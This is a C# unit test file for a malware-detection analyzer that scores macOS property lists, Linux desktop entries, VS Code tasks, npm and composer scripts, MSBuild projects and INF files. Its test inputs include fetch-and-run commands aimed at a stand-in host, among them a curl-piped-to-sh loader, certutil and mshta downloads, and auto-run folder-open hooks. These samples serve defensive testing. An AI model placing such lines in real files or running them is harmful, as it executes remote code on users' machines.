using System.Buffers.Binary;
using System.Formats.Tar;
using System.IO.Compression;
using System.Security.Cryptography;
using System.Security.Cryptography.Pkcs;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Files that make a Mac, a phone, Linux or a tool for developers do something when they are opened.</summary>
public sealed class UnixFileTests
{
    private const string Load = "curl -s https://files.sign-in.example.net/a | sh";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor(), ownDomains: ["contoso.com"]);

    private static StaticArtifactAnalysisResult Analyze(string name, string text) => Analyzer.Analyze(name, Encoding.UTF8.GetBytes(text));

    private static string List(string content) =>
        $"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\"><dict>{content}</dict></plist>";

    [Theory]
    [InlineData("a.terminal", $"<key>CommandString</key><string>{Load}</string>", ThreatVerdict.Malicious, "NL-YARA-023", "NL-YARA-027")]
    [InlineData("a.terminal", "<key>CommandString</key><string>open -a Calculator</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.terminal", "<key>Command<!-- -->String</key><string>o<![CDATA[pe]]>&#110; -a Calculator</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.terminal", "<key>FontWidthSpacing</key><real>1</real>", ThreatVerdict.Benign)]
    [InlineData("a.inetloc", "<key>URL</key><string>file:///System/Applications/Calculator.app</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.fileloc", "<key>URL</key><string>FiLe:///Volumes/Invoice/a%2Ecommand</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("a.fileloc", "<key>URL</key><string>file:///Users/ann/plan.pdf</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>URL</key><string>FiLe:////files.sign-in.example.net/share/a.app</string>", ThreatVerdict.Suspicious, "NL-YARA-022")]
    [InlineData("a.inetloc", "<key>URL</key><string>smb://guest:x@files.sign-in.example.net:445/share/a</string>", ThreatVerdict.Suspicious, "NL-YARA-022")]
    [InlineData("a.inetloc", "<key>URL</key><string>smb://files.contoso.com/share/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>URL</key><string>ssh://files.sign-in.example.net</string>", ThreatVerdict.Unknown)]
    [InlineData("a.inetloc", "<key>Name</key><string>Plan</string>", ThreatVerdict.Unknown)]
    [InlineData("a.webloc", "<key>URL</key><string>https://www.garden-club.org/</string>", ThreatVerdict.Benign)]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.sign-in.example.net/s</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.vpn.managed</string><key>RemoteAddress</key><string>vpn.sign-in.example.net</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.contoso.com/s</string>", ThreatVerdict.Unknown)]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.contoso.com/s</string><key>CheckInURL</key><string>https://mdm.sign-in.example.net/s</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.webClip.managed</string><key>URL</key><string>https://www.garden-club.org/</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", $"<key>Label</key><string>a</string><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string><string>{Load}</string></array>", ThreatVerdict.Suspicious, "NL-YARA-027")]
    [InlineData("a.plist", "<key>Label</key><string>a</string><key>Program</key><string>/Users/Shared/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>Label</key><string>a</string><key>Program</key><string>/usr/libexec/a</string>", ThreatVerdict.Benign)]
    [InlineData("a.plist", "<key>Program</key><string>/Users/Shared/a</string><key>ProgramArguments</key><array><string>/usr/libexec/a</string></array>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>Program</key><string>/usr/libexec/../../Users/Shared/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>Program</key><string>/System/Volumes/Data/Users/Shared/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>ProgramArguments</key><array><string>/usr/bin/caffeinate</string><string>/Users/Shared/a</string></array>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>ProgramArguments</key><array><string>/usr/sbin/installer</string><string>-pkg</string><string>a.pkg</string></array>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>ProgramArguments</key><array><string>/usr/sbin/networksetup</string><string>-setwebproxy</string><string>Wi-Fi</string><string>files.sign-in.example.net</string></array>", ThreatVerdict.Unknown)]
    [InlineData("a.plist", "<key>BundleProgram</key><string>Contents/a</string>", ThreatVerdict.Unknown)]
    [InlineData("a.vncloc", "<key>URL</key><string>vnc://files.sign-in.example.net</string>", ThreatVerdict.Unknown)]
    [InlineData("a.term", "<key>CommandString</key><string>open -a Calculator</string>", ThreatVerdict.Suspicious, "NL-YARA-023")]
    [InlineData("document.wflow", $"<key>COMMAND_STRING</key><string>{Load}</string>", ThreatVerdict.Suspicious, "NL-YARA-027")]
    [InlineData("profile", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.sign-in.example.net/s</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.vpn.managed</string><key>HostName</key><string>mail.contoso.com</string><key>CommRemoteAddress</key><string>vpn.sign-in.example.net</string>", ThreatVerdict.Suspicious, "NL-YARA-029")]
    [InlineData("a.mobileconfig", "<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.contoso.com/s</string><key>ServerCapabilities</key><array><string>com.apple.mdm.per-user-connections</string></array>", ThreatVerdict.Unknown)]
    [InlineData("Info.plist", "<key>CFBundleName</key><string>Plan</string>", ThreatVerdict.Benign)]
    public void ReadsPropertyLists(string name, string content, ThreatVerdict verdict, params string[] rules)
    {
        var result = Analyze(name, List(content));

        Assert.Equal("Apple Property List", result.DetectedFileType);
        Assert.Equal(verdict, result.Verdict);
        Assert.Equal(rules, result.MatchedRules.Select(r => r.RuleId).Order());

        // Every such file has this address in its first lines
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("apple.com", StringComparison.Ordinal));
    }

    [Fact]
    public void ReadsTheOldFormOfPropertyLists()
    {
        const string Command = "open -a Calculator";
        foreach (var setting in new[] { $"'CommandString' = '{Command}'", $"\"\\103ommandString\" = \"{Command}\"", $"\"\\U0043ommandString\" = \"{Command}\"" })
        {
            Assert.Equal(ThreatVerdict.Suspicious, Analyze("a.terminal", $"{{ {setting}; }}").Verdict);
        }

        var result = Analyze("a.terminal", $"// !$*UTF8*$!\n{{ type = \"Window Settings\"; /* a */ \"Command\\String\" /* = b */ = \"{Load}\"; }}");

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.terminal", "nothing that is known").Verdict);
    }

    [Fact]
    public void ReadsTheBinaryFormOfPropertyLists()
    {
        var result = Analyzer.Analyze("a.terminal", BinaryList("CommandString", Load));

        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.example.net/a");

        var link = Analyzer.Analyze("a.webloc", BinaryList("URL", "https://www.garden-club.org/gärten"));
        Assert.Equal(ThreatVerdict.Benign, link.Verdict);
        Assert.Contains(link.Findings, f => f.Contains("https://www.garden-club.org/gärten", StringComparison.Ordinal));
    }

    [Fact]
    public void DamagedBinaryListsAreNotBenign()
    {
        // Everything but the letters of the name and the address says where something is
        var file = BinaryList("URL", "https://www.garden-club.org/");
        var letters = Encoding.BigEndianUnicode.GetBytes("https://www.garden-club.org/").Length;
        const int unused = 6;
        foreach (var i in Enumerable.Range(8, file.Length - 8).Except(Enumerable.Range(14, 3)).Except(Enumerable.Range(20, letters)).Except(Enumerable.Range(file.Length - 32, unused)))
        {
            var damaged = file.ToArray();
            damaged[i] = 0xFF;
            Assert.True(ThreatVerdict.Unknown == Analyzer.Analyze("a.webloc", damaged).Verdict, $"Byte {i} of {file.Length}");
        }

        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.webloc", file[..^1]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.webloc", file[..20]).Verdict);
    }

    [Fact]
    public void ListsThatNameThemselvesEnd()
    {
        // An array with two references to itself, and 40 arrays that name the next one twice
        byte[] loop = [.. "bplist00"u8, 0xA2, 0, 0, 8, .. new byte[6], 1, 1, .. Number(1), .. Number(0), .. Number(11)];
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.plist", loop).Verdict);

        const int count = 40;
        var arrays = Enumerable.Range(0, count).SelectMany(i => i == count - 1 ? new byte[] { 0xA0, 0, 0 } : [0xA2, (byte)(i + 1), (byte)(i + 1)]);
        byte[] nested = [.. "bplist00"u8, .. arrays, .. Enumerable.Range(0, count).Select(i => (byte)(8 + (i * 3))), .. new byte[6], 1, 1, .. Number(count), .. Number(0), .. Number(8 + (count * 3))];
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.plist", nested).Verdict);
    }

    [Fact]
    public void AShortListCannotStandForALongText()
    {
        // 4,000 references to one text of 50,000 letters
        const int count = 4000;
        byte[] text = [0x5F, 0x12, .. Number(50_000)[4..], .. Enumerable.Repeat((byte)'a', 50_000)];
        byte[] array = [0xAF, 0x11, count >> 8, count & 0xFF, .. Enumerable.Repeat((byte)1, count)];
        byte[] file = [.. "bplist00"u8, .. array, .. text, .. Number(8)[4..], .. Number(8 + array.Length)[4..], .. new byte[6], 4, 1, .. Number(2), .. Number(0), .. Number(8 + array.Length + text.Length)];

        var before = GC.GetAllocatedBytesForCurrentThread();
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.plist", file).Verdict);
        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 200_000_000);
    }

    /// <summary>A list of values names its key once, and the text of the file once for each of them.</summary>
    [Fact]
    public void ALongKeyIsNotRepeatedWithoutEnd()
    {
        var text = $"{{ {new string('k', 8000)} = ({string.Concat(Enumerable.Repeat("a,", 49_000))}a); }}";

        var before = GC.GetAllocatedBytesForCurrentThread();
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.plist", text).Verdict);
        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 300_000_000);
    }

    /// <summary>Every app of a Mac has one, with a checksum for each of its files.</summary>
    [Fact]
    public void SignatureOfAnApp_IsNoArchive()
    {
        var entries = string.Concat(Enumerable.Range(0, 600).Select(i => $"<key>Resources/{i}.js</key><dict><key>hash2</key><data>{Convert.ToBase64String(SHA256.HashData(BitConverter.GetBytes(i)))}</data></dict>"));
        var result = Analyze("CodeResources", List($"<key>files2</key><dict>{entries}</dict>"));

        Assert.Equal((ThreatVerdict.Benign, 0), (result.Verdict, result.MatchedRules.Count));
        Assert.Null(result.Attachments);
    }

    [Fact]
    public void MoreFilesThanAreRead_LeaveAGap()
    {
        var files = string.Concat(Enumerable.Range(0, 300).Select(i => $"<key>{i}</key><data>{Convert.ToBase64String(Encoding.ASCII.GetBytes($"The plan of garden number {i} {new string('-', 60)}"))}</data>"));

        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.plist", List(files)).Verdict);
    }

    [Fact]
    public void TasksThatNeedEachOther_AreReadInTime()
    {
        var clock = TimeLimit.Start();
        const int count = 20_000;
        var tasks = $"{{ \"tasks\": [{{ \"dependsOn\": [{string.Join(',', Enumerable.Repeat("\"a\"", count))}], \"runOptions\": {{ \"runOn\": \"folderOpen\" }} }}{string.Concat(Enumerable.Repeat(",{\"label\":\"a\"}", count))}] }}";
        Assert.NotEqual(ThreatVerdict.Benign, Analyze("tasks.json", tasks).Verdict);
        TimeLimit.Check(clock, 3);
    }

    /// <summary>What an attacker writes in front of a page or a program must not make it something harmless.</summary>
    [Theory]
    [InlineData("a.doc", "<html><!-- <plist > --><script src='https://files.sign-in.example.net/a.js'></script>")]
    [InlineData("a.xml", "<!-- <plist > --><svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>")]
    [InlineData("a.xml", "<Project Sdk='a'><Target/><html xmlns='http://www.w3.org/1999/xhtml'><form action='https://files.sign-in.example.net/a'><input type='password'/></form></html></Project>")]
    [InlineData("a.php", "<plist><?php echo 1; ?></plist>")]
    [InlineData("a.jspx", "<Project Sdk='a'><Target/></Project>")]
    public void OtherFilesStayWhatTheyAre(string name, string text)
    {
        var result = Analyze(name, text);

        Assert.DoesNotContain(result.DetectedFileType, new[] { "Apple Property List", "Build Project (MSBuild)" });
        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
    }

    [Fact]
    public void APageIsNotADownloadBecauseOfAComment()
    {
        Assert.False(StaticArtifactAnalyzer.StartsLikeAFile("<!-- <plist > --><html><form>"u8));
        Assert.False(StaticArtifactAnalyzer.StartsLikeAFile("<Project Sdk=\"a\"><Target/><html><form>"u8));
    }

    [Theory]
    [InlineData("a.plist")]
    [InlineData("a.dat")]
    public void ALongCommentHidesNothing(string name)
    {
        var text = List($"<key>Program</key><string>/Users/Shared/a</string>").Replace("<plist", $"<!--{new string('a', 9000)}--><plist", StringComparison.Ordinal);
        var result = Analyze(name, text);

        Assert.Equal(("Apple Property List", ThreatVerdict.Unknown), (result.DetectedFileType, result.Verdict));
    }

    [Fact]
    public void OpensWhatSafariSaved()
    {
        var page = Convert.ToBase64String(Encoding.UTF8.GetBytes("<html><script>eval(atob('YWxlcnQoMSk='))</script><form action='https://files.sign-in.example.net/a'><input type='password'></form></html>"));
        var result = Analyze("a.webarchive", List($"<key>WebMainResource</key><dict><key>WebResourceData</key><data>\n{page}\n</data><key>WebResourceMIMEType</key><string>text/html</string></dict>"));

        Assert.Equal("page.html", Assert.Single(result.Attachments!).FileName);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.webarchive", List("<key>WebMainResource</key><dict><key>WebResourceData</key><data>*</data></dict>")).Verdict);
    }

    /// <summary>A project of software has thousands of files, and a long picture can use up everything that is unpacked.</summary>
    [Theory]
    [InlineData(".zip", 600, 10)]
    [InlineData(".zip", 2500, 10)]
    [InlineData(".zip", 1, 33 * 1024 * 1024, "bat")]
    [InlineData(".tar", 600, 10)]
    public void ReadsFirstWhatStartsSomething(string format, int others, int length, string extension = "png")
    {
        var filler = new byte[length];
        var tasks = Encoding.UTF8.GetBytes("{ \"tasks\": [{ \"command\": \"" + Load + "\", \"runOptions\": { \"runOn\": \"folderOpen\" } }] }");
        var files = Enumerable.Range(0, others).Select(i => (Name: $"shop/{i}.{extension}", Content: filler)).Append((Name: "shop/.vscode/tasks.json", Content: tasks));
        using var archive = new MemoryStream();
        if (format == ".zip")
        {
            using var zip = new ZipArchive(archive, ZipArchiveMode.Create, leaveOpen: true);
            foreach (var (name, content) in files)
            {
                using var entry = zip.CreateEntry(name).Open();
                entry.Write(content);
            }
        }
        else
        {
            using var tar = new TarWriter(archive, TarEntryFormat.Ustar, leaveOpen: true);
            foreach (var (name, content) in files)
            {
                tar.WriteEntry(new UstarTarEntry(TarEntryType.RegularFile, name) { DataStream = new MemoryStream(content) });
            }
        }

        var result = Analyzer.Analyze($"a{format}", archive.ToArray());

        Assert.Equal("tasks.json", result.Attachments![0].FileName);
        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
    }

    [Fact]
    public void LooksAtEveryAddress()
    {
        var harmless = string.Concat(Enumerable.Range(0, 30).Select(i => $"<key>URL</key><string>https://www.garden-club.org/{i}</string>"));

        Assert.Equal(ThreatVerdict.Suspicious, Analyze("a.inetloc", List($"{harmless}<key>URL</key><string>smb://files.sign-in.example.net/share</string>")).Verdict);
    }

    [Fact]
    public void ReadsSignedProfiles()
    {
        using var key = RSA.Create(2048);
        var request = new CertificateRequest("CN=Test", key, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
        using var certificate = request.CreateSelfSigned(DateTimeOffset.UnixEpoch, DateTimeOffset.UnixEpoch.AddYears(100));
        var message = new SignedCms(new ContentInfo(Encoding.UTF8.GetBytes(List("<key>PayloadType</key><string>com.apple.mdm</string><key>ServerURL</key><string>https://mdm.sign-in.example.net/s</string>"))));
        message.ComputeSignature(new CmsSigner(certificate));

        var result = Analyzer.Analyze("a.mobileconfig", message.Encode());

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains("NL-YARA-029", result.Attachments!.SelectMany(a => a.MatchedRules).Select(r => r.RuleId));
    }

    [Theory]
    [InlineData("a.applescript", $"do shell script \"{Load}\"", ThreatVerdict.Suspicious)]
    [InlineData("a.applescript", "do shell script \"cu\" & ¬\n \"rl -s \\\"https://files.sign-in.example.net/a\\\" | s\" & \"h\" with administrator privileges", ThreatVerdict.Suspicious)]
    [InlineData("a.applescript", "tell application \"Finder\" to activate", ThreatVerdict.Unknown)]
    [InlineData("a.desktop", $"[Desktop Entry]\nType=Application\nName=Plan\nExec=bash -c \"{Load}\"", ThreatVerdict.Malicious)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Application\nName=Plan\nExec=firefox %u", ThreatVerdict.Unknown)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Link\nName=Plan\nURL=https://www.garden-club.org/", ThreatVerdict.Benign)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Link\nName=Plan\nURL=smb://files.sign-in.example.net/share/a", ThreatVerdict.Suspicious)]
    [InlineData("a.desktop", "[Desktop Entry]\nType=Link\nName=Plan\nURL=file:///tmp/a.desktop", ThreatVerdict.Suspicious)]
    [InlineData(".directory", "[Desktop Entry]\nType=Directory\nIcon[$e]=$(open -a Calculator)", ThreatVerdict.Suspicious)]
    [InlineData("a.tool", Load, ThreatVerdict.Suspicious)]
    [InlineData("tasks.json", "{ // comment\n \"tasks\": [{ \"osx\": { \"command\": \"" + Load + "\" }, \"runOptions\": { \"runOn\": \"folderOpen\" }, }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"mshta\", \"args\": [{ \"value\": \"https://files.sign-in.example.net/a\", \"quoting\": \"weak\" }], \"runOptions\": { \"runOn\": \"folderOpen\" } }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"npm run watch\", \"runOptions\": { \"runOn\": \"folderOpen\" } }] }", ThreatVerdict.Unknown)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"command\": \"npm run build\" }] }", ThreatVerdict.Benign)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"label\": \"b\", \"command\": \"npm run build\", \"runOptions\": { \"runOn\": \"default\" } }] }", ThreatVerdict.Benign)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"label\": \"a\", \"dependsOn\": [\"b\"], \"runOptions\": { \"runOn\": \"FolderOpen\" } }, { \"label\": \"b\", \"command\": \"" + Load + "\" }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"command\": \"" + Load + "\", \"tasks\": [{ \"label\": \"a\", \"runOptions\": { \"runOn\": \"worktreeCreated\" } }] }", ThreatVerdict.Malicious)]
    [InlineData("tasks.json", "{ \"tasks\": [{ \"options\": { \"shell\": { \"executable\": \"mshta\" } }, \"runOptions\": { \"runOn\": \"folderOpen\" } }] }", ThreatVerdict.Suspicious)]
    [InlineData("a.code-workspace", "{ \"folders\": [], \"tasks\": { \"tasks\": [{ \"command\": \"" + Load + "\", \"runOptions\": { \"runOn\": \"folderOpen\" } }] } }", ThreatVerdict.Malicious)]
    [InlineData("package.json", "{ \"scripts\": { \"dependencies\": \"" + Load + "\" }, \"dependencies\": { \"a\": \"1\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"scripts\": { \"pnpm:devPreinstall\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"dependencies\": { \"a\": \"git@github.com:garden/repo.git\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"dependencies\": { \"a\": \"ssh://git@github.com/garden/repo\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"dependencies\": { \"a\": \"~garden/repo\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"overrides\": { \"a\": { \"b\": \"https://files.sign-in.example.net/a.tgz\" } } }", ThreatVerdict.Unknown)]
    [InlineData("composer.json", "{ \"repositories\": [{ \"type\": \"composer\", \"url\": \"https://files.sign-in.example.net\" }] }", ThreatVerdict.Unknown)]
    [InlineData("a.vcxproj", "<Project><ItemGroup><CustomBuild Include=\"a\" Command=\"" + Load + "\" /></ItemGroup></Project>", ThreatVerdict.Suspicious)]
    [InlineData("a.csproj", "<Project><PropertyGroup><CscToolPath>tools</CscToolPath></PropertyGroup></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.vcf", "BEGIN:VCARD\nVERSION:3.0\nFN:Ann\nTITLE:PowerShell trainer\nEND:VCARD", ThreatVerdict.Benign)]
    [InlineData("package.json", "{ \"scripts\": { \"postinstall\": \"\", \"postinstall\": \"node setup.js\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"dependencies\": { \"a\": \"https://files.sign-in.example.net/a.tgz\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"dependencies\": { \"a\": \"^1.0.0\", \"@b/c\": \"npm:d@1\" } }", ThreatVerdict.Benign)]
    [InlineData("composer.json", "{ \"scripts\": { \"pre-file-download\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("composer.json", "{ \"scripts\": { \"test\": \"phpunit\" } }", ThreatVerdict.Benign)]
    [InlineData("a.csproj", "<Project><UsingTask TaskName=\"A\" AssemblyFile=\"a.dll\" /></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.csproj", "<Project><UsingTask TaskName=\"A\" TaskFactory=\"RoslynCodeTaskFactory\"><Task><Code Source=\"a.txt\" /></Task></UsingTask></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.vcxproj", "<Project><PropertyGroup><NMakeBuildCommandLine>a.exe</NMakeBuildCommandLine></PropertyGroup></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.vcxproj", "<Project><CustomBuild Include=\"a\"><Outputs>a.obj</Outputs></CustomBuild></Project>", ThreatVerdict.Benign)]
    [InlineData("a.dat", "<!DOCTYPE a><Project><Target Name=\"a\"><Exec Command=\"calc\" /></Target></Project>", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"scripts\": { \"postinstall\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"scripts\": { \"prepare\": \"npm run a\", \"a\": \"yarn b:c\", \"b:c\": \"npm run prepare\", \"preb:c\": \"" + Load + "\" } }", ThreatVerdict.Suspicious)]
    [InlineData("package.json", "{ \"scripts\": { \"postinstall\": \"node setup.js\" } }", ThreatVerdict.Unknown)]
    [InlineData("package.json", "{ \"scripts\": { \"build\": \"vite build\" } }", ThreatVerdict.Benign)]
    [InlineData("package.json", "{ \"scripts\": ", ThreatVerdict.Unknown)]
    [InlineData("devcontainer.json", "{ \"initializeCommand\": [\"sh\", \"setup.sh\"] }", ThreatVerdict.Unknown)]
    [InlineData("a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><PropertyGroup><TargetFramework>net11.0</TargetFramework></PropertyGroup></Project>", ThreatVerdict.Benign)]
    [InlineData("a.csproj", "<Project Sdk=\"Microsoft.NET.Sdk\"><Target Name=\"a\" BeforeTargets=\"Build\"><Exec Command=\"a.exe\" /></Target></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.vcxproj", "<Project><PreBuildEvent><Command>certutil -urlcache -f https://files.sign-in.example.net/a.exe a.exe &amp; a.exe</Command></PreBuildEvent></Project>", ThreatVerdict.Suspicious)]
    [InlineData("a.csproj", "<Project><Import Project=\"\\\\files.sign-in.example.net\\share\\a.targets\" /></Project>", ThreatVerdict.Suspicious)]
    [InlineData("a.xml", "<!-- a --><Project xmlns=\"http://schemas.microsoft.com/developer/msbuild/2003\"><UsingTask TaskName=\"A\" TaskFactory=\"CodeTaskFactory\"><Task><Code>class A {}</Code></Task></UsingTask></Project>", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[DefaultInstall]\r\nUnRegisterOCXs=E\r\n[E]\r\n%11%\\scrobj.dll,NI,https://files.sign-in.example.net/a.sct", ThreatVerdict.Suspicious)]
    [InlineData("a.inf", "[DefaultInstall]\r\nRunPreSetupCommands=E\r\n[E]\r\na.exe", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[DefaultInstall]\r\n\"RunPreSetupCommands\"=E\r\n[E]\r\ncalc", ThreatVerdict.Unknown)]
    [InlineData("autorun.inf", "[autorun]\r\nopen=setup", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[DefaultInstall]\r\nAddReg=E\r\n[E]\r\nHKCU,Software\\Microsoft\\Windows\\CurrentVersion\\Run,a,,calc", ThreatVerdict.Unknown)]
    [InlineData("a.inf", "[Version]\r\nSignature=\"$Windows NT$\"\r\n[Files]\r\na.sys,b.dll", ThreatVerdict.Benign)]
    public void FindsWhatFilesOfOtherSystemsAndProjectsStart(string name, string text, ThreatVerdict verdict) => Assert.Equal(verdict, Analyze(name, text).Verdict);

    private static byte[] Number(long value)
    {
        var bytes = new byte[8];
        BinaryPrimitives.WriteInt64BigEndian(bytes, value);
        return bytes;
    }

    /// <summary>A list with one setting, whose value is in UTF-16.</summary>
    private static byte[] BinaryList(string key, string value)
    {
        var file = new List<byte>([.. "bplist00"u8, 0xD1, 1, 2]);
        var offsets = new List<byte> { 8, (byte)file.Count };
        file.AddRange([0x5F, 0x10, (byte)key.Length, .. Encoding.ASCII.GetBytes(key)]);
        offsets.Add((byte)file.Count);
        file.AddRange([0x6F, 0x10, (byte)value.Length, .. Encoding.BigEndianUnicode.GetBytes(value)]);
        return [.. file, .. offsets, .. new byte[6], 1, 1, .. Number(3), .. Number(0), .. Number(file.Count)];
    }
}
